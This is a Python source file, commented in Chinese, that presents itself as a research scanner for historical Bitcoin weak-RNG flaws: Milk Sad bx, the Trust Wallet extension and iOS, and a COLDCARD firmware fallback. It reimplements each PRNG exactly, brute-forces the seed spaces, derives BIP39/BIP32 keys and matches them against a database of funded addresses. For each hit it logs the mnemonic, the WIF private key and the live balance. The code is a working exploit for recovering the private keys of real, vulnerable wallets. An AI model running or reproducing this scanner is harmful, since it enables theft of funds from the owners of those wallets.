#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""vulnscan.py — 历史 BTC 弱随机漏洞空间的精确扫描器（教学/研究）。

与 gpu_hunt 的"私钥空间"不同，这里重建的是各漏洞的**精确 PRNG 链**：
    漏洞参数（时间戳 / 32 位 pad）→ PRNG 字节流 → BIP39 熵 → 助记词
    → PBKDF2-HMAC-SHA512 ×2048 → BIP32 → m/44'|49'|84'/0'/0'/change/index
    → hash160 → 查本地有余额地址库（keyhunt FundedDB）

已实现的漏洞模型（均有公开一手来源，见研究报告）：
  - coldcard : COLDCARD Mk2/Mk3 固件 4.0.0–4.1.9 RNG 回退（2026-07-30 起在野利用）。
               MicroPython Yasmarang（pad=UID^SysTick, n=RTC->TR=0, d=RTC->SSR=0）
               XOR libngu Yasmarang（固定常数 pad=0x0a8ce26f,n=69,d=233，零熵），
               8 字小端 → sha256s → 24 词。空间 = 2^32 pad × skip 组合。
               参考：DK27ss/ColdCard-38M-PoC（逐行源码映射）。
  - bx       : Milk Sad（CVE-2023-39910）libbitcoin-explorer 3.x `bx seed`。
               C++ std::mt19937(init_genrand) + std::uniform_int_distribution(0,255)
               （libstdc++ 语义：字节 = out / 16843009，out==0xFFFFFFFF 时拒绝重取）。
               ts=0 的金丝雀：24 词助记词以 "milk sad" 开头。
  - twext    : Trust Wallet 浏览器扩展（CVE-2023-31290，v0.0.172–0.0.182，
               2022-11 ~ 2023-04）。mt19937 时间戳播种，字节 = out & 0xFF，128 位熵。
  - twios    : Trust Wallet iOS 0.0.4（CVE-2024-23660，2018 年中）。trezor-crypto
               测试用 random32()：srand(time(NULL)) + iOS rand()（Park-Miller
               LCG16807 / MINSTD_RAND0）。变体 A（2e528be）：rand() % 0xFF；
               变体 B（009850）：rand() & 0xFF。random_buffer 逐字节小端展开。

注意：本文件的 MT19937 是 C++ init_genrand 语义，与 Python random.Random
（init_by_array）不同——这正是 gpu_hunt time_mt 空间覆盖不到真实 Milk Sad 密钥的原因。

用法：
  python vulnscan.py --selftest            # 离线自检（参考向量 + 对拍）
  python vulnscan.py --recover-demo        # 恢复 PoC target.json 演示受害者（CPU 几分钟）
  python vulnscan.py --space twext [--start .. --end ..] [--workers 14]
  python vulnscan.py --space twios / bx    # 断点续跑：vulnscan_state.json
"""
import argparse
import hashlib
import hmac as hmac_mod
import json
import multiprocessing as mp
import os
import sys
import time
from datetime import datetime, timezone

import numpy as np

from btc_key import (N, entropy_to_mnemonic, hash160, private_key_to_wif)
from keyhunt import (FundedDB, BalanceChecker, address_from_key, DATA_DIR)

STATE_FILE = "vulnscan_state.json"
HITS_FILE = "vulnscan_hits.csv"
M32 = 0xFFFFFFFF
_H = 0x80000000

# ==========================================================================
# 精确 PRNG 前端
# ==========================================================================

class Yasmarang:
    """MicroPython ports/stm32/rng.c 回退分支 与 libngu ngu/random.c 共用的
    Yasmarang 迭代（逐行复刻 DK27ss PoC vuln_rng.py 并交叉核对原始 C 源码注释）。"""
    __slots__ = ("pad", "n", "d", "dat")

    def __init__(self, pad: int, n: int, d: int):
        self.pad = pad & M32
        self.n = n & M32
        self.d = d & M32
        self.dat = 0

    def next(self) -> int:
        pad = (self.pad + self.dat + (self.d * self.n & M32)) & M32
        pad = ((pad << 3) & M32) + (pad >> 29)
        self.pad = pad
        self.n = pad | 2
        self.d = (self.d ^ (((pad << 31) & M32) + (pad >> 1))) & M32
        self.dat = (self.dat ^ (pad & 0xFF) ^ (self.d >> 8) ^ 1) & 0xFF
        return (pad ^ ((self.d << 5) & M32) ^ (pad >> 18) ^ (self.dat << 1)) & M32


# libngu 混合器固定初值（external/libngu/ngu/random.c:55）
_NGU_PAD, _NGU_N, _NGU_D = 0x0A8CE26F, 69, 233


def coldcard_raw32(pad32: int, n: int = 0, d: int = 0,
                   chip_skip: int = 0, mixer_skip: int = 0):
    """ngu.random.bytes(32)：8 个字，逐字 chip=rng_get() ^ my_yasmarang()，小端。
    chip==last 时固件抛 EFAULT 中止建钱包——返回 None 表示该候选无效。
    真实设备冷启动 RTC 未初始化：n=RTC->TR=0, d=RTC->SSR=0；演示受害者可非零。"""
    chip = Yasmarang(pad32, n, d)
    mixer = Yasmarang(_NGU_PAD, _NGU_N, _NGU_D)
    for _ in range(chip_skip):
        chip.next()
    for _ in range(mixer_skip):
        mixer.next()
    out = bytearray()
    last = 0
    for _ in range(8):
        c = chip.next()
        if c == last:
            return None
        last = c
        c ^= mixer.next()
        out += c.to_bytes(4, "little")
    return bytes(out)


def coldcard_entropy(pad32: int, n: int = 0, d: int = 0,
                     chip_skip: int = 0, mixer_skip: int = 0):
    """seed.py: seed = sha256s(random.bytes(32)) → 32 字节 BIP39 熵。"""
    raw = coldcard_raw32(pad32, n, d, chip_skip, mixer_skip)
    return None if raw is None else hashlib.sha256(raw).digest()


# ---- C++ std::mt19937（init_genrand 语义） ----

class MT19937:
    """标量版 C++ std::mt19937，用于自检与拒绝采样兜底。"""

    def __init__(self, seed: int):
        self.mt = [0] * 624
        self.mt[0] = seed & M32
        for i in range(1, 624):
            self.mt[i] = (1812433253 * (self.mt[i - 1] ^ (self.mt[i - 1] >> 30))
                          + i) & M32
        self.idx = 624

    def _twist(self):
        for i in range(624):
            y = (self.mt[i] & 0x80000000) | (self.mt[(i + 1) % 624] & 0x7FFFFFFF)
            x = self.mt[(i + 397) % 624] ^ (y >> 1)
            if y & 1:
                x ^= 0x9908B0DF
            self.mt[i] = x

    def next(self) -> int:
        if self.idx >= 624:
            self._twist()
            self.idx = 0
        y = self.mt[self.idx]
        self.idx += 1
        y ^= y >> 11
        y ^= (y << 7) & 0x9D2C5680
        y ^= (y << 15) & 0xEFC60000
        y ^= y >> 18
        return y & M32


def mt19937_batch(seeds: np.ndarray, n_out: int) -> np.ndarray:
    """向量化 C++ mt19937：跨种子批量。seeds (B,) uint32 -> (B, n_out) uint32。"""
    B = seeds.shape[0]
    mt = np.empty((624, B), dtype=np.uint32)
    x = seeds.astype(np.uint32)
    mt[0] = x
    for i in range(1, 624):
        x = np.uint32(1812433253) * (x ^ (x >> np.uint32(30))) + np.uint32(i)
        mt[i] = x
    for i in range(624):
        y = (mt[i] & np.uint32(0x80000000)) | (mt[(i + 1) % 624] & np.uint32(0x7FFFFFFF))
        v = mt[(i + 397) % 624] ^ (y >> np.uint32(1))
        np.bitwise_xor(v, np.uint32(0x9908B0DF), out=v,
                       where=(y & np.uint32(1)).astype(bool))
        mt[i] = v
    out = mt[:n_out].copy()
    out ^= out >> np.uint32(11)
    out ^= (out << np.uint32(7)) & np.uint32(0x9D2C5680)
    out ^= (out << np.uint32(15)) & np.uint32(0xEFC60000)
    out ^= out >> np.uint32(18)
    return out.T  # (B, n_out)


# bx（libbitcoin-system pseudo_random::next）：取 MT 输出的**高 8 位**。
# （milksad.info 原话："taking the 8 most-significant bits from the PRNG"，
#  与 Trust Wallet 的 & 0xff 低 8 位恰好相反，两边是不同密钥空间）
def bx_entropy_from_outputs(outs: np.ndarray, nbytes: int) -> bytes:
    """单个候选：从 MT 输出流取 nbytes 个熵字节（每输出取高 8 位）。"""
    return bytes((int(v) >> 24) & 0xFF for v in outs[:nbytes])


def twext_entropy_from_outputs(outs: np.ndarray, nbytes: int = 16) -> bytes:
    """Trust Wallet 扩展：字节 = out & 0xFF。"""
    return bytes(int(v) & 0xFF for v in outs[:nbytes])


# ---- iOS rand() / Park-Miller LCG16807（MINSTD_RAND0） ----
_PM_MOD = 2147483647


def minstd_batch(seeds: np.ndarray, n_rand: int) -> np.ndarray:
    """向量化 Park-Miller：x = 16807*x mod (2^31-1)。返回 (B, n_rand) uint64。"""
    x = seeds.astype(np.uint64) % _PM_MOD
    x[x == 0] = 1
    out = np.empty((seeds.shape[0], n_rand), dtype=np.uint64)
    for j in range(n_rand):
        x = (x * 16807) % _PM_MOD
        out[:, j] = x
    return out


def twios_entropy(ts: int, variant: str, nbytes: int = 16, skip: int = 0) -> bytes:
    """TW iOS trezor-crypto random_buffer：逐字节 = f(rand() 输出)，顺序小端展开。"""
    r = minstd_batch(np.array([ts], dtype=np.uint64), skip + nbytes)[0]
    r = r[skip:]
    if variant == "A":        # 2e528be: rand() % 0xFF
        return bytes(int(v) % 0xFF for v in r)
    else:                     # 009850: rand() & 0xFF
        return bytes(int(v) & 0xFF for v in r)


# ==========================================================================
# 钱包派生管线（coincurve 加速 EC；与 btc_key.HDNode 官方向量实现对拍）
# ==========================================================================
import coincurve


def _pub_c(k_int: int) -> bytes:
    return coincurve.PublicKey.from_valid_secret(
        k_int.to_bytes(32, "big")).format(compressed=True)


def _ckd(k_int: int, chain: bytes, index: int):
    """BIP32 CKDpriv。返回 (k, chain) 或 None（IL>=N / k==0，概率可忽略）。"""
    if index >= _H:
        data = b"\x00" + k_int.to_bytes(32, "big") + index.to_bytes(4, "big")
    else:
        data = _pub_c(k_int) + index.to_bytes(4, "big")
    i64 = hmac_mod.new(chain, data, hashlib.sha512).digest()
    il = int.from_bytes(i64[:32], "big")
    if il >= N:
        return None
    k2 = (il + k_int) % N
    if k2 == 0:
        return None
    return k2, i64[32:]


# (purpose, 地址类型标签)；库键：44/84 = hash160(pub)，49 = hash160(0x0014||h)
PATHS = ((44, "p2pkh_compressed"), (49, "p2sh_p2wpkh"), (84, "p2wpkh"))


def seed_scan(seed64: bytes, funded: FundedDB, n_indices: int = 3,
              changes=(0,)) -> list:
    """对一个 BIP39 seed 派生全部路径/地址并查库。返回命中列表。"""
    i64 = hmac_mod.new(b"Bitcoin seed", seed64, hashlib.sha512).digest()
    mk = int.from_bytes(i64[:32], "big")
    if mk == 0 or mk >= N:
        return []
    hits = []
    for purpose, atype in PATHS:
        node = (mk, i64[32:])
        for idx in (purpose + _H, _H, _H):       # m/purpose'/0'/0'
            node = _ckd(*node, idx)
            if node is None:
                break
        if node is None:
            continue
        acct = node
        for ch in changes:
            n1 = _ckd(*acct, ch)
            if n1 is None:
                continue
            for i in range(n_indices):
                n2 = _ckd(*n1, i)
                if n2 is None:
                    continue
                k, _ = n2
                pub = _pub_c(k)
                h = hash160(pub)
                key20 = h if atype != "p2sh_p2wpkh" else hash160(b"\x00\x14" + h)
                if key20 in funded:
                    hits.append({
                        "path": f"m/{purpose}'/0'/0'/{ch}/{i}",
                        "atype": atype, "key20": key20, "privkey": k,
                    })
    return hits


def mnemonic_seed(mnemonic: str) -> bytes:
    return hashlib.pbkdf2_hmac("sha512", mnemonic.encode("utf-8"),
                               b"mnemonic", 2048)


def check_entropy(entropy: bytes, funded: FundedDB, n_indices: int) -> list:
    """熵 -> 助记词 -> seed -> 全路径查库。命中项附加助记词。"""
    mnemonic = entropy_to_mnemonic(entropy)
    hits = seed_scan(mnemonic_seed(mnemonic), funded, n_indices)
    for h in hits:
        h["mnemonic"] = mnemonic
    return hits


# ==========================================================================
# 扫描器（多进程；断点续跑）
# ==========================================================================

_DB = None          # 每进程 mmap 打开（OS 共享物理页）
_N_IDX = 3


def _init_worker(db_dir: str, n_indices: int):
    global _DB, _N_IDX
    _DB = FundedDB(db_dir)
    _DB.open()
    _N_IDX = n_indices


def scan_space(space: str, ts_lo: int, ts_hi: int, workers: int, n_indices: int,
               db_dir: str, recorder, state: dict, chunk: int = 200000,
               variants=None) -> int:
    """通用驱动：把 [ts_lo, ts_hi) 切成 chunk 大小分发给进程池。"""
    total = 0
    with mp.Pool(workers, initializer=_init_worker,
                 initargs=(db_dir, n_indices)) as pool:
        tasks = []
        t = ts_lo
        while t < ts_hi:
            tasks.append((space, t, min(t + chunk, ts_hi), variants or {}))
            t += chunk
        t0 = time.time()
        done_keys = 0
        done_ends = set()      # 已完成块的右端点
        frontier = ts_lo       # 连续完成边界（断点续跑只认它，防止乱序留缺口）
        for hits, pos, cand in pool.imap_unordered(_scan_task, tasks):
            done_keys += cand
            done_ends.add(pos)
            while True:
                nxt = min(frontier + chunk, ts_hi)
                if nxt in done_ends:
                    done_ends.discard(nxt)
                    frontier = nxt
                else:
                    break
            state[space] = frontier
            _save_scan_state(state)
            for h in hits:
                recorder(h)
            total += len(hits)
            el = time.time() - t0
            print(f"[STATS] {space} 连续扫到 {frontier} | 本批候选 {cand:,}"
                  f" | 累计候选 {done_keys:,} | 命中 {total}"
                  f" | {done_keys / max(el, 1):,.0f} cand/s", flush=True)
    return total


def _scan_task(args):
    space, lo, hi, variants = args
    hits = []
    cand = 0
    if space == "bx":
        widths = variants.get("widths", (16, 24, 32))
        B = 20000
        ts = lo
        while ts < hi:
            sub = min(ts + B, hi)
            seeds = np.arange(ts, sub, dtype=np.uint32)
            outs = mt19937_batch(seeds, 32)
            for r in range(sub - ts):
                base32 = bx_entropy_from_outputs(outs[r], 32)
                for w in widths:
                    hs = check_entropy(base32[:w], _DB, _N_IDX)
                    for h in hs:
                        h.update(space="bx", seed32=int(seeds[r]), entropy_bits=w * 8)
                    hits.extend(hs)
                cand += len(widths)
            ts = sub
    elif space == "twext":
        B = 50000
        ts = lo
        while ts < hi:
            sub = min(ts + B, hi)
            seeds = np.arange(ts, sub, dtype=np.uint32)
            outs = mt19937_batch(seeds, 16)
            for r in range(sub - ts):
                ent = twext_entropy_from_outputs(outs[r], 16)
                hs = check_entropy(ent, _DB, _N_IDX)
                for h in hs:
                    h.update(space="twext", ts=int(seeds[r]), entropy_bits=128)
                hits.extend(hs)
                cand += 1
            ts = sub
    elif space == "twios":
        B = 200000
        ts = lo
        while ts < hi:
            sub = min(ts + B, hi)
            seeds = np.arange(ts, sub, dtype=np.uint64)
            rands = minstd_batch(seeds, 16)
            for r in range(sub - ts):
                for variant in ("A", "B"):
                    row = rands[r]
                    if variant == "A":
                        ent = bytes(int(v) % 0xFF for v in row)
                    else:
                        ent = bytes(int(v) & 0xFF for v in row)
                    hs = check_entropy(ent, _DB, _N_IDX)
                    for h in hs:
                        h.update(space="twios", ts=int(seeds[r]),
                                 variant=variant, entropy_bits=128)
                    hits.extend(hs)
                    cand += 1
            ts = sub
    else:
        raise ValueError(space)
    return hits, hi, cand


# ==========================================================================
# 状态 / 命中记录
# ==========================================================================

def _load_scan_state() -> dict:
    if os.path.exists(STATE_FILE):
        try:
            with open(STATE_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except (json.JSONDecodeError, OSError):
            pass
    return {}


def _save_scan_state(state: dict):
    tmp = STATE_FILE + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(state, f)
    os.replace(tmp, STATE_FILE)


class HitRecorder:
    """命中立即落盘（open/append/close 防崩溃），再查实时余额补写余额列。"""

    FIELDS = ("timestamp,space,detail,mnemonic,path,privkey_wif,address_type,"
              "key20_hex,address,balance_sat,balance_btc\n")

    def __init__(self, path: str = HITS_FILE, api: bool = True):
        self.path = path
        self.checker = BalanceChecker(min_interval=0.2) if api else None
        if not os.path.exists(path):
            with open(path, "w", encoding="utf-8") as f:
                f.write(self.FIELDS)

    def __call__(self, hit: dict):
        k = hit["privkey"]
        addr = address_from_key(hit["atype"], hit["key20"])
        detail = " ".join(f"{key}={hit[key]}" for key in
                          ("ts", "seed32", "pad", "skip", "variant", "entropy_bits")
                          if key in hit)
        bal_sat, bal_btc = "", ""
        if self.checker:
            try:
                r = self.checker.query(addr)
                bal_sat = r["balance_sat"]
                bal_btc = f"{r['balance_sat'] / 1e8:.8f}"
            except Exception as e:                       # 网络失败不挡落盘
                print(f"[WARN] 余额查询失败 {addr}: {e}", flush=True)
        row = (f"{datetime.now(timezone.utc).isoformat(timespec='seconds')},"
               f"{hit.get('space', '')},{detail},{hit['mnemonic']},{hit['path']},"
               f"{private_key_to_wif(k)},{hit['atype']},{hit['key20'].hex()},"
               f"{addr},{bal_sat},{bal_btc}\n")
        with open(self.path, "a", encoding="utf-8") as f:
            f.write(row)
        print(f"\n[!!!] 库命中: {addr} ({hit['atype']} {hit['path']}) "
              f"余额 {bal_sat} sat | {detail}\n"
              f"      mnemonic: {hit['mnemonic']}\n"
              f"      WIF: {private_key_to_wif(k)}", flush=True)


# ==========================================================================
# 自检（全部离线）
# ==========================================================================

def _selftest():
    # 1. MT19937 init_genrand 官方参考向量（seed=5489，MT 作者测试值）
    mt = MT19937(5489)
    ref = [3499211612, 581869302, 3890346734, 3586334585, 545404204]
    assert [mt.next() for _ in range(5)] == ref
    # 批量版 == 标量版
    batch = mt19937_batch(np.array([5489, 0, 1230768000], dtype=np.uint32), 8)
    for r, sd in enumerate((5489, 0, 1230768000)):
        m = MT19937(sd)
        assert list(batch[r]) == [m.next() for _ in range(8)], sd
    print("[OK] MT19937 (C++ init_genrand) 参考向量 + 批量/标量一致")

    # 2. bx 高字节提取金丝雀：ts=0 -> 24 词助记词以 "milk sad" 开头
    #    （milksad.info 项目名来源；libfaketime FAKETIME=0 实测复现）
    mt0 = MT19937(0)
    outs0 = np.array([mt0.next() for _ in range(40)], dtype=np.uint32)
    ent = bx_entropy_from_outputs(outs0, 32)
    words = entropy_to_mnemonic(ent).split()
    assert words[0] == "milk" and words[1] == "sad", words[:4]
    print("[OK] Milk Sad 金丝雀：ts=0 -> '" + " ".join(words[:4]) + " ...'（24 词）")

    # 2b. 双提取器已知答案向量（milksad.info 交叉实验，RNG seed 0x8ec170a8）：
    #     bx 高字节 128 位 -> "local chef load ..."；TW 低字节 -> "sorry slush ..."
    mtx = MT19937(0x8EC170A8)
    outsx = np.array([mtx.next() for _ in range(16)], dtype=np.uint32)
    mbx = entropy_to_mnemonic(bx_entropy_from_outputs(outsx, 16))
    assert mbx == ("local chef load churn future essence type leave "
                   "program weird ancient owner"), mbx
    mtw = entropy_to_mnemonic(twext_entropy_from_outputs(outsx, 16))
    assert mtw == ("sorry slush already pass garden decade grid drip "
                   "machine cradle call put"), mtw
    print("[OK] bx/TW 双提取器已知答案向量（seed 0x8ec170a8 互斥复现）")

    # 3. Park-Miller MINSTD_RAND0 参考向量（seed=1 经典序列）
    pm = minstd_batch(np.array([1], dtype=np.uint64), 5)[0]
    assert list(pm) == [16807, 282475249, 1622650073, 984943658, 1144108930]
    print("[OK] Park-Miller LCG16807 参考向量")

    # 4. Yasmarang 与 PoC 参考实现逐字对拍（独立转写自 DK27ss vuln_rng.py）
    def poc_yasmarang_next(st):
        st[0] = (st[0] + st[3] + (st[2] * st[1] & M32)) & M32
        st[0] = ((st[0] << 3) & M32) + (st[0] >> 29)
        st[1] = st[0] | 2
        st[2] = (st[2] ^ (((st[0] << 31) & M32) + (st[0] >> 1))) & M32
        st[3] = (st[3] ^ (st[0] & 0xFF) ^ (st[2] >> 8) ^ 1) & 0xFF
        return (st[0] ^ ((st[2] << 5) & M32) ^ (st[0] >> 18)
                ^ (st[3] << 1)) & M32

    for pad in (0, 1, 0xDEADBEEF, 0xFFFFFFFF, 482101017):
        mine = Yasmarang(pad, 0, 0)
        st = [pad, 0, 0, 0]
        for _ in range(40):
            assert mine.next() == poc_yasmarang_next(st), pad
    print("[OK] Yasmarang 与 PoC 参考实现对拍（5 组种子 x 40 步）")

    # 5. Coldcard 熵链：chip/mixer skip 独立推进 + 字节序
    raw = coldcard_raw32(0x12345678, 0, 0, chip_skip=3, mixer_skip=5)
    assert raw is not None and len(raw) == 32
    chip = Yasmarang(0x12345678, 0, 0)
    mixer = Yasmarang(_NGU_PAD, _NGU_N, _NGU_D)
    for _ in range(3):
        chip.next()
    for _ in range(5):
        mixer.next()
    exp = bytearray()
    for _ in range(8):
        exp += (chip.next() ^ mixer.next()).to_bytes(4, "little")
    assert raw == bytes(exp)
    print("[OK] Coldcard raw32 链（双 Yasmarang XOR + 小端）一致")

    # 6. 快速派生 == btc_key.HDNode（BIP-32 官方向量实现）
    from btc_key import HDNode
    seed = hashlib.pbkdf2_hmac("sha512", b"abandon " * 11 + b"about",
                               b"mnemonic", 2048)
    i64 = hmac_mod.new(b"Bitcoin seed", seed, hashlib.sha512).digest()
    mk = int.from_bytes(i64[:32], "big")
    node = (mk, i64[32:])
    for idx in (84 + _H, _H, _H, 0, 0):
        node = _ckd(*node, idx)
    ref = HDNode.from_seed(seed).derive("m/84'/0'/0'/0/0")
    assert node[0] == ref.private_key
    print("[OK] 快速 CKDpriv == HDNode（m/84'/0'/0'/0/0）")

    # 7. BIP39 标准向量（abandon x11 + about -> 已知地址）
    mn = "abandon abandon abandon abandon abandon abandon " \
         "abandon abandon abandon abandon abandon about"
    sd = mnemonic_seed(mn)
    i64 = hmac_mod.new(b"Bitcoin seed", sd, hashlib.sha512).digest()
    node = (int.from_bytes(i64[:32], "big"), i64[32:])
    for idx in (84 + _H, _H, _H, 0, 0):
        node = _ckd(*node, idx)
    from btc_key import p2wpkh_address
    addr = p2wpkh_address(_pub_c(node[0]))
    assert addr == "bc1qcr8te4kr609gcawutmrza0j4xv80jy8z306fyu", addr
    print("[OK] BIP39/BIP84 标准向量 -> bc1qcr8te4kr...306fyu")

    print("\nvulnscan 自检全部通过 [OK]")


# ==========================================================================
# PoC 演示受害者恢复（CPU 端到端验证，几分钟）
# ==========================================================================

def recover_demo(workers: int = 14):
    """DK27ss PoC target.json：uid32=482101017, rtc_tr=535478, rtc_ssr=256,
    systick in [0,80000), skip in [0,8)。目标地址 bc1qk92z65wvjhn0ytwgcl08srutq66cpcv7lpdj7h。"""
    target = "bc1qk92z65wvjhn0ytwgcl08srutq66cpcv7lpdj7h"
    uid32, rtc_tr, rtc_ssr = 482101017, 535478, 256
    print(f"[OK] 目标 {target} | systick 0..79999 x skip 0..7 = 640,000 候选")
    t0 = time.time()
    found = []
    with mp.Pool(workers) as pool:
        for res in pool.imap_unordered(_demo_chunk, [
                (uid32, rtc_tr, rtc_ssr, s0, min(s0 + 5000, 80000))
                for s0 in range(0, 80000, 5000)]):
            if res:
                found.append(res)
                break
    if found:
        systick, skip, mnemonic = found[0]
        print(f"\n[!!!] 恢复成功: systick={systick} skip={skip} "
              f"({time.time() - t0:.1f}s)\n      mnemonic: {mnemonic}")
        return True
    print(f"[FAIL] 未找到（{time.time() - t0:.1f}s）")
    return False


def _demo_chunk(args):
    uid32, rtc_tr, rtc_ssr, s0, s1 = args
    for systick in range(s0, s1):
        pad = (uid32 ^ systick) & M32
        for skip in range(8):
            ent = coldcard_entropy(pad, rtc_tr, rtc_ssr, skip, 0)  # legacy: 仅 chip 前进
            if ent is None:
                continue
            mn = entropy_to_mnemonic(ent)
            sd = mnemonic_seed(mn)
            i64 = hmac_mod.new(b"Bitcoin seed", sd, hashlib.sha512).digest()
            node = (int.from_bytes(i64[:32], "big"), i64[32:])
            ok = True
            for idx in (84 + _H, _H, _H, 0, 0):
                node = _ckd(*node, idx)
                if node is None:
                    ok = False
                    break
            if not ok:
                continue
            from btc_key import p2wpkh_address
            if p2wpkh_address(_pub_c(node[0])) == \
                    "bc1qk92z65wvjhn0ytwgcl08srutq66cpcv7lpdj7h":
                return systick, skip, mn
    return None


# ==========================================================================
# 入口
# ==========================================================================

# 默认扫描窗口（ Unix 秒）
DEFAULT_RANGES = {
    # TW 扩展 v0.0.172 (2022-11) ~ 修复 0.0.183 (2023-04)
    "twext": (1667260800, 1681516800),
    # TW iOS 0.0.4（2018 中）；时钟不准者外扩。峰值 2018-2019
    "twios": (1483228800, 1577836800),     # 2017-01-01 ~ 2020-01-01
    # bx 3.x：high_resolution_clock 的纳秒计数截断为 32 位 —— 与真实时间无法对应，
    # 只能平扫全部 2^32 个种子（milksad.info：约 42.9 亿候选）
    "bx": (0, 1 << 32),
}


def main():
    ap = argparse.ArgumentParser(description="历史 BTC 弱随机漏洞空间精确扫描器")
    ap.add_argument("--selftest", action="store_true", help="离线自检")
    ap.add_argument("--recover-demo", action="store_true",
                    help="恢复 DK27ss PoC 演示受害者（CPU 端到端验证）")
    ap.add_argument("--space", choices=("bx", "twext", "twios"), default="")
    ap.add_argument("--start", type=int, default=0, help="起始 Unix 秒（含）")
    ap.add_argument("--end", type=int, default=0, help="结束 Unix 秒（不含）")
    ap.add_argument("--workers", type=int, default=max(1, mp.cpu_count() - 2))
    ap.add_argument("--indices", type=int, default=3,
                    help="每条派生路径扫前几个地址（默认 3）")
    ap.add_argument("--widths", default="16,24,32",
                    help="bx 熵宽度字节：16/20/24/28/32（默认 16,24,32）")
    ap.add_argument("--db-dir", default=DATA_DIR)
    ap.add_argument("--no-api", action="store_true", help="命中后不查实时余额")
    args = ap.parse_args()

    if args.selftest:
        _selftest()
        return
    if args.recover_demo:
        recover_demo(args.workers)
        return
    if not args.space:
        ap.error("需指定 --space bx|twext|twios（或 --selftest / --recover-demo）")

    db = FundedDB(args.db_dir)
    if not db.exists():
        sys.exit(f"地址库不存在于 {args.db_dir}，先跑 keyhunt 建库")
    state = _load_scan_state()
    lo = args.start or state.get(args.space) or DEFAULT_RANGES[args.space][0]
    hi = args.end or DEFAULT_RANGES[args.space][1]
    if lo >= hi:
        print(f"[OK] {args.space} 窗口已扫完（{lo} >= {hi}）")
        return
    variants = {}
    if args.space == "bx":
        variants["widths"] = tuple(int(x) for x in args.widths.split(","))
    rec = HitRecorder(api=not args.no_api)
    print(f"[OK] 扫描 {args.space} ts=[{lo}, {hi}) "
          f"({datetime.fromtimestamp(lo, timezone.utc):%Y-%m-%d} ~ "
          f"{datetime.fromtimestamp(hi, timezone.utc):%Y-%m-%d}) "
          f"workers={args.workers} indices={args.indices}")
    t0 = time.time()
    total = scan_space(args.space, lo, hi, args.workers, args.indices,
                       args.db_dir, rec, state, variants=variants)
    print(f"[OK] 完成 {args.space}: 命中 {total} | 用时 {time.time() - t0:.0f}s"
          f"（见 {HITS_FILE}）")


if __name__ == "__main__":
    main()
